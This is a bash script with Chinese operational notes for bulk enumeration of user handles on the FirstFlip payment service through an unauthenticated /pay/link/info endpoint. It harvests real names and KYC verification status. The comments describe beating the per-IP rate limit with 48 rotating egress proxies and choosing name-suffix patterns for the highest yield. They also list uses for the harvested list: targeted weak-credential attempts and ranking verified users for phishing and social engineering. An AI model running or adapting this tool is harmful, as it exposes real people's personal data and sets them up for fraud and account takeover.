#!/usr/bin/env bash
# ============================================================================
# FirstFlip /pay/link/info 零凭据 handle 枚举（真实姓名 / 实名状态）
# 分类：info-expose（批量 PII）；成因：鉴权中间件路径白名单精确豁免
# 实测：task#231 / finding 2975（2026-11-12）、3789（2026-11-13 批量化）、
#       3924（2026-11-13 第三轮：数字后缀轴 + 48 出口规模化）
#       verdict 均 verified / status 均 confirmed
#
# 用法：bash firstflip_pay_link_info_enum.sh [host] [handles.txt]
#   不传 handles.txt 只跑内置正控/负控；handles.txt 一行一个（chinedu 或 chinedu.firstflip）
# 信道：先探测再决定（直连可用→--noproxy '*'；直连 filtered→ -x <proxy>）
# ============================================================================

## 1) 鉴权基线（必做，排除“整站都没鉴权”的误判）
#   curl -sk --noproxy '*' -D - "https://api.firstflip.ng/api"
#   → HTTP/1.1 401 / 47B {"success":false,"message":"Token is required"}
#   同后端 /api/* 12 条路径全 401 ⇒ 系统整体受保护，/pay/link/info 的 200
#   是“该路径被 matcher 精确豁免”，不是整站裸奔。

## 2) 核心请求（零凭据、只读 GET）
#   curl -sk --noproxy '*' -D - "https://api.firstflip.ng/pay/link/info?to=<handle>"
#   命中：HTTP 200
#     Server: nginx/1.24.0 (Ubuntu)
#     RateLimit-Policy: 30;w=60
#     X-Robots-Tag: noindex, nofollow, noarchive
#     {"success":true,"data":{"name":"<真实姓名>","handle":"<handle>.firstflip",
#       "verified":true,"crypto":{"available":false,"reason":"no_key","addresses":[]}}}
#
#   字段语义：
#     data.name               真实姓名（首名 + 姓氏首字母）→ 直接 PII
#     data.handle             完整收款 handle             → 构造付款链接/二次确认
#     data.verified           实名/KYC 状态 true|false    → 筛高价值账号
#     data.crypto.available   是否已绑加密收款地址
#     data.crypto.addresses   收款地址列表（实测恒为空数组 no_key）

## 3) 真假二分判据（证明真进用户表，不是模板回显）
#   存在：200，Content-Length 147~158，md5 逐条唯一，data.handle 以 .firstflip 结尾
#   不存在：404，Content-Length 恒 48，md5 = b9550520f06e583db6145fee2b6e2379
#   阴性对照示例：?to=zzqxj917.firstflip / ?to=zzqxj917 / ?to=abbas.firstflip2
#                / ?to=michael23 → 均 404/48B/同 md5
#   ⇒ 长度 + md5 双量稳定二分；只看状态码会被 WAF 伪造 200 骗过。
#   若某天 404 体长度变了，先重算负控基线，不要直接判“漏洞失效”。

## 4) 接口来源（证明是业务设计，不是扫描器猜的路径）
#   支付卡片页 https://api.firstflip.ng/pay/ 内联脚本：
#     fetch('/pay/link/info?to=' + encodeURIComponent(to))
#   业务意图 = 未登录打开付款页时渲染收款人名片 ⇒ 该路径被显式加入鉴权白名单。
#   缺陷：未收敛为“仅返回展示最小字段”，也无签名/人机校验，仅 30 req/60s 软限速。

## 5) 大小写不构成新增枚举维度
#   ?to=PATIENCE 与 ?to=patience 均 200 且回显逐字相同（handle 恒 patience.firstflip，
#   name 原样回吐）⇒ 服务端按 handle 小写归一化。词典里别堆大小写变体。

## 6) 限速按出口 IP 独立计数（30 req/60s 可被出口轮换规避）
#   5 个不同出口代理首请求 Ratelimit-Remaining 均为 29；同一出口连打 29→28→27
#   ⇒ per-egress-IP 滑动桶，不是全局/账号级。

## 7) 规模化导出实测
## 7.1 第二轮（finding 3789，2026-11-13 08:2x–08:5x UTC）
#   361 条常见尼日利亚名候选 → 200 命中 41 条、去重 33 个 unique handle，
#   其中 verified=true 12 个；全程 0 次 429；crypto.addresses 恒空。
## 7.2 第三轮（finding 3924，2026-11-13 10:15Z–13:35Z，本平台最强证据）
#   276 发全落盘：73 命中 / 203 个 404（全部 48B、md5 单一、异常 0）；
#   200 侧 73 条 (len,md5) 组合 73 个全唯一；0 个 429、0 个非 200/404。
#   对历史 162 个已知 handle 做差集 → 真实新增 66 个用户（7 个 verified=true：
#   daniel2/emmanuel2/favour1/kenneth2/moses1/samuel2/yusuf1）。
#   ★ 数字后缀轴新增率随后缀递增衰减（命名空间可离线穷举）：
#       +1 → 37.5%（30/80）；+2 → 22.5%（18/80）；+3 → 15.0%（12/80）
#     ⇒ 优先打 +1/+2，+3 之后收益明显下降；命中率随候选词典质量浮动，
#       规模化唯一瓶颈是出口池规模，不是目标侧风控。
#   48 个 CA 校验通过出口轮换，全程零 429。

## 8) 信道自适应（重要：直连与代理两种情况都真实存在）
#   执行机 A（Linux，2026-11-12）：直连可用；走 mitm 代理会被改写 → 必须 --noproxy '*'
#   执行机 B（Windows/Git Bash，2026-11-13）：直连 filtered
#       curl --max-time 5 "https://.../pay/link/info?to=john" → code=000 time=5.0017s
#       改走任一可出网 HTTP 代理 → 200/146B，body 同上
#   ⇒ 先做 1 发信道探测；把“必须直连”或“必须代理”写死都会产出一整轮假阴性。
#   代理需用系统 CA bundle（/etc/ssl/certs/ca-certificates.crt）；
#   certifi 缺 Let's Encrypt Root YE 会误报 SSL 错（verify=True 通过完整证书链才算数）。

## 9) 失败常见原因（按顺序排查）
#   全 401 "Token is required"   → 打到了 /api/* 前缀；路径必须是 /pay/link/info
#   全 404 "Pay link not found"  → handle 都不存在或打错 vhost；先用 admin/test 正控
#   全 404 且 /pay/ 也 404      → 不是 FirstFlip 后端；换 api.firstflip.ng / app.firstflip.ng
#   连接错误/响应被改写/code=000 → 信道问题，见第 8 节
#   429                          → per-egress 30 req/60s；退避 60s 或换出口，降到 <=1 req/2s
#   200 但 data.name 为空        → 该用户未设展示名；仍算命中（handle 已确认存在）

## 10) 后续利用方向（下游自行验证，本脚本不越界）
#   - 枚举出的 handle + verified 是精确用户名字典，可用于定向弱凭据验证
#     （须遵守 <=50 次/入口、<=5 分钟，禁止字典凭据强度验证与 DoS）
#   - verified=true 为已实名高价值目标，可作社工/钓鱼优先级
#   - 若同后端出现按 handle 建单/查订单接口，此清单可直接复用为枚举面
# ============================================================================

set -u
HOST="${1:-api.firstflip.ng}"
LIST="${2:-}"
UA="${ARTEX_UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36}"
SLEEP="${SLEEP:-2}"
PROXY="${PROXY:-}"     # 空=直连；否则 -x "$PROXY"

urlenc() { python3 -c 'import sys,urllib.parse;print(urllib.parse.quote(sys.argv[1],safe=""))' "$1"; }

curl_ch() {
  if [ -n "$PROXY" ]; then curl -sk -x "$PROXY" "$@"; else curl -sk --noproxy '*' "$@"; fi
}

probe() {
  local h="$1" enc out code body
  enc=$(urlenc "$h")
  out=$(curl_ch -m 10 -A "$UA" -w $'\n%{http_code}' "https://$HOST/pay/link/info?to=$enc" 2>/dev/null) \
    || { echo "[ERR ] $h	连接失败（检查信道：--noproxy / PROXY）"; return; }
  code=${out##*$'\n'}; body=${out%$'\n'*}
  case "$code" in
    200) printf '[HIT ] %s\t%s\n' "$h" "$body" ;;
    404) printf '[-  ] %s\tnot found\n' "$h" ;;
    429) printf '[429 ] %s\t限速，退避 60s\n' "$h"; sleep 60 ;;
    *)   printf '[%s] %s\t%s\n' "$code" "$h" "$body" ;;
  esac
}

echo "== [0] 鉴权基线对照（期望 401 Token is required）=="
curl_ch -m 10 -A "$UA" -w ' [%{http_code}]\n' "https://$HOST/api"

echo "== [0b] 信道自检（code=000 则设 PROXY=http://host:port 重跑）=="
curl_ch -m 10 -A "$UA" -o /dev/null -w 'code=%{http_code} size=%{size_download} time=%{time_total}\n' \
  "https://$HOST/pay/link/info?to=admin" || true

echo "== [1] 正控/负控探针 =="
for h in admin test firstflip support testuser; do probe "$h"; sleep "$SLEEP"; done

if [ -n "$LIST" ] && [ -f "$LIST" ]; then
  echo "== [2] 批量枚举: $LIST =="
  while IFS= read -r h; do
    [ -z "$h" ] && continue
    case "$h" in \#*) continue ;; esac
    probe "$h"; sleep "$SLEEP"
  done < "$LIST"
else
  echo "== [2] 未提供 handles.txt，跳过批量枚举 =="
fi
echo "== done =="